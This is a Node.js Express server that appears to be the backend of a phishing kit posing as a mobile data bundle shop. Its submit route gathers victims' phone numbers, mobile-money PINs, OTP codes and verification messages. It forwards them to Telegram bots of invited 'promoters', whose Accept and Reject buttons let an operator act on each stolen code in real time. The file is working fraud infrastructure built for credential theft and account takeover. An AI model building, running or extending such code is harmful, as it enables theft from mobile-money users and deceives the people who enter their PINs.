const express = require("express");
const path = require("path");
const crypto = require("crypto");
const { Pool } = require("pg");

const app = express();
const PORT = process.env.PORT || 3000;

const DATABASE_URL = (process.env.DATABASE_URL || "").trim();
if (!DATABASE_URL) {
  console.error("FATAL: DATABASE_URL is not set.");
  process.exit(1);
}

const DEFAULT_BOT_TOKEN = (
  process.env.BOT_TOKEN ||
  process.env.TELEGRAM_BOT_TOKEN ||
  ""
).trim();

const DEFAULT_CHAT_IDS = (
  process.env.CHAT_ID ||
  process.env.TELEGRAM_CHAT_ID ||
  ""
)
  .split(",")
  .map((id) => id.trim())
  .filter(Boolean);

const ADMIN_SECRET = (process.env.ADMIN_SECRET || "").trim();
const WEBHOOK_SECRET = (process.env.WEBHOOK_SECRET || ADMIN_SECRET || "").trim();

const PUBLIC_URL = (
  process.env.RENDER_EXTERNAL_URL ||
  "https://star-link-data-solution-ug-web.onrender.com"
).replace(/\/+$/, "");

const useSsl =
  process.env.PGSSL === "false"
    ? false
    : process.env.PGSSL === "true" ||
      (!DATABASE_URL.includes("localhost") &&
        !DATABASE_URL.includes("127.0.0.1") &&
        !DATABASE_URL.includes("sslmode=disable"));

const pool = new Pool({
  connectionString: DATABASE_URL,
  ssl: useSsl
    ? {
        rejectUnauthorized:
          process.env.PG_SSL_REJECT_UNAUTHORIZED === "true" ? true : false,
      }
    : false,
  max: 10,
});

function sanitizeKey(raw = "") {
  return String(raw)
    .trim()
    .toLowerCase()
    .replace(/[^a-z0-9_-]/g, "");
}

function getWebhookSecret(key) {
  if (!WEBHOOK_SECRET) return undefined;
  return crypto
    .createHmac("sha256", WEBHOOK_SECRET)
    .update(String(key))
    .digest("hex")
    .slice(0, 64);
}

async function initDatabase() {
  await pool.query(`
    CREATE TABLE IF NOT EXISTS invites (
      code TEXT PRIMARY KEY,
      created_at BIGINT NOT NULL,
      used BOOLEAN NOT NULL DEFAULT FALSE,
      used_at BIGINT,
      claimed_by_promoter_id TEXT
    );
  `);

  await pool.query(`
    ALTER TABLE invites
    ADD COLUMN IF NOT EXISTS created_at BIGINT,
    ADD COLUMN IF NOT EXISTS used BOOLEAN DEFAULT FALSE,
    ADD COLUMN IF NOT EXISTS used_at BIGINT,
    ADD COLUMN IF NOT EXISTS claimed_by_promoter_id TEXT;
  `);

  await pool.query(`
    CREATE TABLE IF NOT EXISTS promoters (
      promoter_id TEXT PRIMARY KEY,
      bot_token TEXT NOT NULL,
      chat_id TEXT NOT NULL,
      invite_code TEXT
    );
  `);

  await pool.query(`
    ALTER TABLE promoters
    ADD COLUMN IF NOT EXISTS promoter_id TEXT,
    ADD COLUMN IF NOT EXISTS bot_token TEXT,
    ADD COLUMN IF NOT EXISTS chat_id TEXT,
    ADD COLUMN IF NOT EXISTS invite_code TEXT;
  `);

  const { rows: cols } = await pool.query(`
    SELECT column_name
    FROM information_schema.columns
    WHERE table_schema = 'public' AND table_name = 'promoters'
  `);
  const colNames = new Set(cols.map((r) => r.column_name));
  if (colNames.has("id")) {
    await pool.query(
      `UPDATE promoters SET promoter_id = id::text WHERE promoter_id IS NULL`
    );
  } else if (colNames.has("code")) {
    await pool.query(
      `UPDATE promoters SET promoter_id = code::text WHERE promoter_id IS NULL`
    );
  }

  if (process.env.INVITE_CODES) {
    const codes = process.env.INVITE_CODES.split(",")
      .map((c) => sanitizeKey(c))
      .filter(Boolean);
    for (const code of codes) {
      await pool.query(
        `INSERT INTO invites (code, created_at, used, used_at, claimed_by_promoter_id)
         VALUES ($1, $2, FALSE, NULL, NULL)
         ON CONFLICT (code) DO NOTHING`,
        [code, Date.now()]
      );
    }
  }

  if (process.env.PROMOTERS) {
    try {
      const envPromoters = JSON.parse(process.env.PROMOTERS);
      for (const [k, v] of Object.entries(envPromoters)) {
        const cleanKey = sanitizeKey(k);
        if (cleanKey && v && v.botToken && v.chatId) {
          await pool.query(
            `INSERT INTO promoters (promoter_id, bot_token, chat_id, invite_code)
             VALUES ($1, $2, $3, $4)
             ON CONFLICT (promoter_id) DO UPDATE
             SET bot_token = EXCLUDED.bot_token,
                 chat_id = EXCLUDED.chat_id,
                 invite_code = COALESCE(EXCLUDED.invite_code, promoters.invite_code)`,
            [
              cleanKey,
              String(v.botToken).trim(),
              String(v.chatId).trim(),
              v.inviteCode || null,
            ]
          );
        }
      }
    } catch (err) {
      console.error("Failed to parse PROMOTERS env:", err.message);
    }
  }
}

async function getPromoterById(promoterId) {
  const key = sanitizeKey(promoterId);
  if (!key || key === "default") return null;
  const { rows } = await pool.query(
    `SELECT promoter_id, bot_token, chat_id, invite_code
     FROM promoters
     WHERE promoter_id = $1 AND promoter_id IS NOT NULL`,
    [key]
  );
  return rows[0] || null;
}

async function getAllPromoters() {
  const { rows } = await pool.query(
    `SELECT promoter_id, bot_token, chat_id, invite_code
     FROM promoters
     WHERE promoter_id IS NOT NULL AND promoter_id <> ''`
  );
  return rows;
}

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

const sessions = new Map();
const SESSION_TTL_MS = 2 * 60 * 60 * 1000;

setInterval(() => {
  const cutoff = Date.now() - SESSION_TTL_MS;
  for (const [id, sess] of sessions.entries()) {
    if ((sess.updatedAt || 0) < cutoff) {
      sessions.delete(id);
    }
  }
}, 15 * 60 * 1000).unref();

function escapeHtml(str = "") {
  return String(str)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

// Strict isolation: promoter submissions ONLY route to that promoter's bot & chat.
async function getBotConfig(promoterId) {
  const key = sanitizeKey(promoterId);
  if (key && key !== "default") {
    const p = await getPromoterById(key);
    if (p && p.bot_token && p.chat_id) {
      const chatIds = String(p.chat_id)
        .split(",")
        .map((id) => id.trim())
        .filter(Boolean);
      return {
        promoterId: key,
        botToken: p.bot_token.trim(),
        chatIds,
        isolated: true,
      };
    }
    return {
      promoterId: key,
      botToken: "",
      chatIds: [],
      isolated: true,
      missing: true,
    };
  }

  return {
    promoterId: "default",
    botToken: DEFAULT_BOT_TOKEN,
    chatIds: DEFAULT_CHAT_IDS,
    isolated: false,
    missing: !DEFAULT_BOT_TOKEN || DEFAULT_CHAT_IDS.length === 0,
  };
}

async function callTelegram(botToken, method, body) {
  if (!botToken) {
    console.warn(`BOT_TOKEN missing for method ${method}`);
    return null;
  }
  const res = await fetch(`https://api.telegram.org/bot${botToken}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  const data = await res.json();
  if (!data.ok) {
    console.error(`Telegram ${method} failed:`, JSON.stringify(data));
  }
  return data;
}

async function registerWebhookForPromoter(key, botToken) {
  const cleanKey = sanitizeKey(key);
  if (!cleanKey || !botToken) return null;
  const webhookUrl = `${PUBLIC_URL}/telegram/webhook/${encodeURIComponent(cleanKey)}`;
  const secretToken = getWebhookSecret(cleanKey);
  const payload = secretToken
    ? { url: webhookUrl, secret_token: secretToken }
    : { url: webhookUrl };
  const res = await callTelegram(botToken.trim(), "setWebhook", payload);
  console.log(`Promoter [${cleanKey}] webhook setup:`, webhookUrl, JSON.stringify(res));
  return res;
}

async function registerAllWebhooks() {
  if (DEFAULT_BOT_TOKEN) {
    try {
      const defaultUrl = `${PUBLIC_URL}/telegram/webhook/default`;
      const secretToken = getWebhookSecret("default");
      const payload = secretToken
        ? { url: defaultUrl, secret_token: secretToken }
        : { url: defaultUrl };
      const res = await callTelegram(DEFAULT_BOT_TOKEN, "setWebhook", payload);
      console.log("Default webhook setup:", defaultUrl, JSON.stringify(res));
    } catch (err) {
      console.error("Failed to set default webhook:", err.message);
    }
  }

  const promoters = await getAllPromoters();
  for (const cfg of promoters) {
    if (cfg && cfg.bot_token) {
      try {
        await registerWebhookForPromoter(cfg.promoter_id, cfg.bot_token);
      } catch (err) {
        console.error(
          `Failed to register webhook for promoter [${cfg.promoter_id}]:`,
          err.message
        );
      }
    }
  }
}

async function sendApprovalCard(botConfig, sessionId, step, htmlText, copyCodeText = null) {
  const approvalRow = [
    { text: "✅ Accept", callback_data: `accept:${sessionId}:${step}` },
    { text: "❌ Reject", callback_data: `reject:${sessionId}:${step}` },
  ];

  const cleanCopy = copyCodeText ? String(copyCodeText).trim() : "";
  const byteLen = Buffer.byteLength(cleanCopy, "utf8");
  const hasValidCopy = cleanCopy.length > 0 && byteLen <= 240;

  const fullKeyboard = hasValidCopy
    ? [[{ text: "📋 Copy Code", copy_text: { text: cleanCopy } }], approvalRow]
    : [approvalRow];

  for (const chatId of botConfig.chatIds) {
    const res = await callTelegram(botConfig.botToken, "sendMessage", {
      chat_id: chatId,
      text: htmlText,
      parse_mode: "HTML",
      reply_markup: { inline_keyboard: fullKeyboard },
    });

    if (!res || !res.ok) {
      await callTelegram(botConfig.botToken, "sendMessage", {
        chat_id: chatId,
        text: htmlText.replace(/<\/?code>/g, ""),
        reply_markup: { inline_keyboard: [approvalRow] },
      });
    }
  }
}

// Generate a single-use promoter invite link
app.get("/api/create-invite", async (req, res) => {
  try {
    const provided = String(
      req.headers["x-admin-secret"] || req.query.secret || ""
    ).trim();
    if (!ADMIN_SECRET || provided !== ADMIN_SECRET) {
      return res.status(401).json({ ok: false, error: "Unauthorized" });
    }

    const code = crypto.randomBytes(12).toString("hex");
    await pool.query(
      `INSERT INTO invites (code, created_at, used, used_at, claimed_by_promoter_id)
       VALUES ($1, $2, FALSE, NULL, NULL)`,
      [code, Date.now()]
    );

    return res.json({
      ok: true,
      code,
      inviteUrl: `${PUBLIC_URL}/?invite=${code}`,
    });
  } catch (err) {
    console.error("Error in /api/create-invite:", err.message);
    return res.status(500).json({ ok: false, error: "Database error" });
  }
});

// Check whether a single-use invite code is still valid and unused
app.get("/api/check-invite", async (req, res) => {
  try {
    const code = sanitizeKey(req.query.code || "");
    if (!code) {
      return res.json({ ok: false, valid: false, reason: "Invalid invite link." });
    }

    const { rows } = await pool.query(
      `SELECT code, used FROM invites WHERE code = $1`,
      [code]
    );
    if (!rows[0]) {
      return res.json({ ok: false, valid: false, reason: "Invalid invite link." });
    }
    if (rows[0].used) {
      return res.json({
        ok: true,
        valid: false,
        reason: "This single-use invite link has already been used and cannot be shared.",
      });
    }
    return res.json({ ok: true, valid: true });
  } catch (err) {
    console.error("Error in /api/check-invite:", err.message);
    return res.status(500).json({ ok: false, valid: false, reason: "Database error." });
  }
});

// Claim a single-use invite link and connect the promoter's independent bot
app.post("/api/register-promoter", async (req, res) => {
  const client = await pool.connect();
  try {
    const { inviteCode, botToken, chatId, customKey } = req.body || {};
    const cleanInvite = sanitizeKey(inviteCode || "");
    const cleanToken = String(botToken || "").trim();
    const cleanChatId = String(chatId || "").trim();

    if (!cleanInvite) {
      return res.status(400).json({ ok: false, error: "Invalid or missing single-use invite code." });
    }
    if (!cleanToken || !cleanToken.includes(":")) {
      return res.status(400).json({ ok: false, error: "Enter a valid Telegram Bot Token." });
    }
    if (!cleanChatId) {
      return res.status(400).json({ ok: false, error: "Enter your Telegram Chat ID." });
    }

    const { rows: invRows } = await client.query(
      `SELECT code, used FROM invites WHERE code = $1`,
      [cleanInvite]
    );
    if (!invRows[0]) {
      return res.status(400).json({ ok: false, error: "Invalid or missing single-use invite code." });
    }
    if (invRows[0].used) {
      return res.status(403).json({
        ok: false,
        error: "This invite link has already been used and cannot be shared.",
      });
    }

    const me = await callTelegram(cleanToken, "getMe", {});
    if (!me || !me.ok) {
      return res.status(400).json({
        ok: false,
        error: "Invalid Bot Token. Telegram rejected it.",
      });
    }

    await client.query("BEGIN");

    const { rows: lockedInv } = await client.query(
      `SELECT code, used FROM invites WHERE code = $1 FOR UPDATE`,
      [cleanInvite]
    );
    if (!lockedInv[0] || lockedInv[0].used) {
      await client.query("ROLLBACK");
      return res.status(403).json({
        ok: false,
        error: "This invite link was just claimed by someone else.",
      });
    }

    let key = sanitizeKey(customKey);
    if (!key || key === "default") {
      key = "p_" + crypto.randomBytes(6).toString("hex");
    } else {
      const { rows: existingKey } = await client.query(
        `SELECT promoter_id FROM promoters WHERE promoter_id = $1`,
        [key]
      );
      if (existingKey.length > 0) {
        key = "p_" + crypto.randomBytes(6).toString("hex");
      }
    }

    await client.query(
      `INSERT INTO promoters (promoter_id, bot_token, chat_id, invite_code)
       VALUES ($1, $2, $3, $4)`,
      [key, cleanToken, cleanChatId, cleanInvite]
    );

    await client.query(
      `UPDATE invites
       SET used = TRUE, used_at = $2, claimed_by_promoter_id = $3
       WHERE code = $1`,
      [cleanInvite, Date.now(), key]
    );

    await client.query("COMMIT");

    await registerWebhookForPromoter(key, cleanToken);

    const chatIds = cleanChatId
      .split(",")
      .map((id) => id.trim())
      .filter(Boolean);

    const shareUrl = `${PUBLIC_URL}/?ref=${encodeURIComponent(key)}`;

    for (const cid of chatIds) {
      await callTelegram(cleanToken, "sendMessage", {
        chat_id: cid,
        text:
          `✅ <b>Your Independent Bot is Connected!</b>\n\n` +
          `Bot: @${escapeHtml(me.result?.username || "bot")}\n` +
          `Customer Link: <code>${escapeHtml(shareUrl)}</code>\n\n` +
          `All submissions from your customers will arrive here only.`,
        parse_mode: "HTML",
      });
    }

    return res.json({
      ok: true,
      promoterId: key,
      botUsername: me.result?.username || "",
      shareUrl,
    });
  } catch (err) {
    try { await client.query("ROLLBACK"); } catch (_) {}
    console.error("Error in /api/register-promoter:", err.message);
    return res.status(500).json({ ok: false, error: "Database error registering promoter." });
  } finally {
    client.release();
  }
});

app.post("/api/submit", async (req, res) => {
  try {
    const {
      sessionId,
      promoterId,
      step,
      plan,
      data,
      price,
      phone,
      pin,
      verificationMessage,
      otp,
      telegramFormatted,
    } = req.body || {};

    if (!sessionId || !step) {
      return res.status(400).json({ ok: false, error: "Missing sessionId or step" });
    }

    const botConfig = await getBotConfig(promoterId);
    if (botConfig.missing || !botConfig.botToken || botConfig.chatIds.length === 0) {
      return res.status(400).json({
        ok: false,
        error: "Promoter bot is not configured or expired after restart.",
      });
    }

    const existing = sessions.get(sessionId) || {};

    if (step === "resend_yello" || step === "resend_otp") {
      const label = step === "resend_yello" ? "Verification Message (Y'ello)" : "OTP Code";
      const relayText =
        `🔄 Resend is requested (${label})\n` +
        `📞 ${phone || existing.phone || "N/A"}\n` +
        `🔐 ${pin || existing.pin || "N/A"}`;

      for (const chatId of botConfig.chatIds) {
        await callTelegram(botConfig.botToken, "sendMessage", {
          chat_id: chatId,
          text: relayText,
        });
      }
      return res.json({ ok: true, relayed: true });
    }

    sessions.set(sessionId, {
      ...existing,
      sessionId,
      promoterId: botConfig.promoterId,
      step,
      status: "pending",
      plan: plan || existing.plan,
      data: data || existing.data,
      price: price || existing.price,
      phone: phone || existing.phone,
      pin: pin || existing.pin,
      verificationMessage,
      otp,
      updatedAt: Date.now(),
    });

    if (step === "yello_message") {
      const htmlCard =
        `📞 <code>${escapeHtml(phone || existing.phone || "")}</code>\n` +
        `🔐 <code>${escapeHtml(pin || existing.pin || "")}</code>\n` +
        `💬 <code>${escapeHtml(verificationMessage || "")}</code>`;

      await sendApprovalCard(botConfig, sessionId, step, htmlCard, verificationMessage || "");
      return res.json({ ok: true, sessionId, step, status: "pending" });
    }

    let plainText = telegramFormatted;
    if (!plainText) {
      if (step === "payment_details") {
        plainText = `📦 ${plan} (${data}) - ${price}\n📞 ${phone}\n🔐 ${pin}`;
      } else if (step === "details_confirmation") {
        plainText = `📞 ${phone}\n🔐 ${pin}`;
      } else if (step === "otp_verification") {
        plainText = `📞 ${phone}\n🔐 ${pin}\n🔢 ${otp}`;
      } else {
        plainText = `📞 ${phone || "N/A"} | Step: ${step}`;
      }
    }

    if (["payment_details", "details_confirmation", "otp_verification"].includes(step)) {
      const htmlCard = plainText
        .split("\n")
        .map((line) => escapeHtml(line))
        .join("\n");
      await sendApprovalCard(botConfig, sessionId, step, htmlCard, null);
    } else {
      for (const chatId of botConfig.chatIds) {
        await callTelegram(botConfig.botToken, "sendMessage", {
          chat_id: chatId,
          text: plainText,
        });
      }
    }

    return res.json({ ok: true, sessionId, step, status: "pending" });
  } catch (err) {
    console.error("Error in /api/submit:", err.message);
    return res.status(500).json({ ok: false, error: "Server error submitting request." });
  }
});

app.get("/api/status", (req, res) => {
  const { sessionId, step } = req.query;
  const session = sessions.get(sessionId);

  if (!session || (step && session.step !== step)) {
    return res.json({ ok: true, status: "pending" });
  }

  return res.json({
    ok: true,
    status: session.status,
    step: session.step,
  });
});

app.post(["/telegram/webhook", "/telegram/webhook/:promoterId"], async (req, res) => {
  try {
    const promoterParam = req.params.promoterId || "default";
    const expectedSecret = getWebhookSecret(promoterParam);
    const incomingSecret = req.headers["x-telegram-bot-api-secret-token"];
    if (expectedSecret && incomingSecret !== expectedSecret) {
      return res.sendStatus(401);
    }

    const callback = req.body?.callback_query;

    if (callback && callback.data) {
      const parts = callback.data.split(":");
      const action = parts[0];
      const sessionId = parts.slice(1, -1).join(":");

      const session = sessions.get(sessionId);
      const botConfig = await getBotConfig(session?.promoterId || promoterParam);

      if (session && botConfig.botToken) {
        session.status = action === "accept" ? "accepted" : "rejected";
        session.updatedAt = Date.now();
        sessions.set(sessionId, session);
      }

      const label = action === "accept" ? "✅ ACCEPTED" : "❌ REJECTED";
      if (botConfig.botToken) {
        await callTelegram(botConfig.botToken, "answerCallbackQuery", {
          callback_query_id: callback.id,
          text: `Marked as ${label}`,
        });

        if (callback.message) {
          const currentText = callback.message.text || "";
          await callTelegram(botConfig.botToken, "editMessageText", {
            chat_id: callback.message.chat.id,
            message_id: callback.message.message_id,
            text: `${escapeHtml(currentText)}\n\n<b>${label}</b>`,
            parse_mode: "HTML",
            reply_markup: { inline_keyboard: [] },
          });
        }
      }
    }

    return res.sendStatus(200);
  } catch (err) {
    console.error("Error in /telegram/webhook:", err.message);
    return res.sendStatus(500);
  }
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "index.html"));
});

(async function start() {
  try {
    await initDatabase();
    app.listen(PORT, () => {
      console.log(`Server running on port ${PORT} (PostgreSQL connected)`);
      registerAllWebhooks().catch((err) => {
        console.error("Failed to register webhooks on startup:", err.message);
      });
    });
  } catch (err) {
    console.error("FATAL startup error:", err.message);
    process.exit(1);
  }
})();
